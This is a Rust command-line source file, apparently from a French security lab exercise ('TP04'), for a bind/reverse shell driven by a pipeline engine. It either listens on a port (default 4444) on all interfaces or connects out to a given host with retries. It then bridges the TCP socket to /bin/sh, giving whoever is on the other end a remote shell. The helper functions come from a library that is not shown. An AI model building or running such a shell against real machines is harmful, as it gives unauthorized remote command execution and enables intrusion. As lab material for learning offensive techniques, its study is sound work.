//! shell_tp04 — bind/reverse shell piloté par le moteur de pipelines.
//!
//! stdout = événements NDJSON ; la socket TCP = canal shell.

use clap::Parser;
use serde_json::json;
use shell_tp04::{connecter, ecouter, emit, pont_shell};

#[derive(Parser)]
#[command(about = "Bind/reverse shell (TP04) : pont TCP <-> shell")]
struct Args {
    /// `bind` : écoute sur --port ; `connect` : joint --hote:--port.
    #[arg(long, default_value = "bind")]
    mode: String,
    /// Hôte distant (mode connect).
    #[arg(long, default_value = "127.0.0.1")]
    hote: String,
    /// Port d'écoute (bind) ou distant (connect).
    #[arg(long, default_value_t = 4444)]
    port: u16,
    /// Shell à exécuter.
    #[arg(long, default_value = "/bin/sh")]
    shell: String,
    /// Tentatives de connexion (mode connect).
    #[arg(long, default_value_t = 10)]
    reconnexions: u32,
}

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    let args = Args::parse();
    emit(
        "start",
        json!({"tool": "shell_tp04", "total": 1, "desc": format!("mode {} port {}", args.mode, args.port)}),
    );
    let r = async {
        match args.mode.as_str() {
            "bind" => {
                let (l, _a) = ecouter(&format!("0.0.0.0:{}", args.port)).await?;
                emit("ready", json!({}));
                let (sock, _) = l.accept().await?;
                pont_shell(sock, &args.shell).await
            }
            "connect" => {
                let sock = connecter(&args.hote, args.port, args.reconnexions).await?;
                emit("ready", json!({}));
                pont_shell(sock, &args.shell).await
            }
            m => anyhow::bail!("mode inconnu : {m}"),
        }
    }
    .await;
    match r {
        Ok(()) => emit(
            "done",
            json!({"found": 0, "ms": 0, "out": null, "json_out": null, "interrupted": false}),
        ),
        Err(e) => {
            emit("error", json!({"msg": format!("{e:#}")}));
            std::process::exit(1);
        }
    }
    Ok(())
}
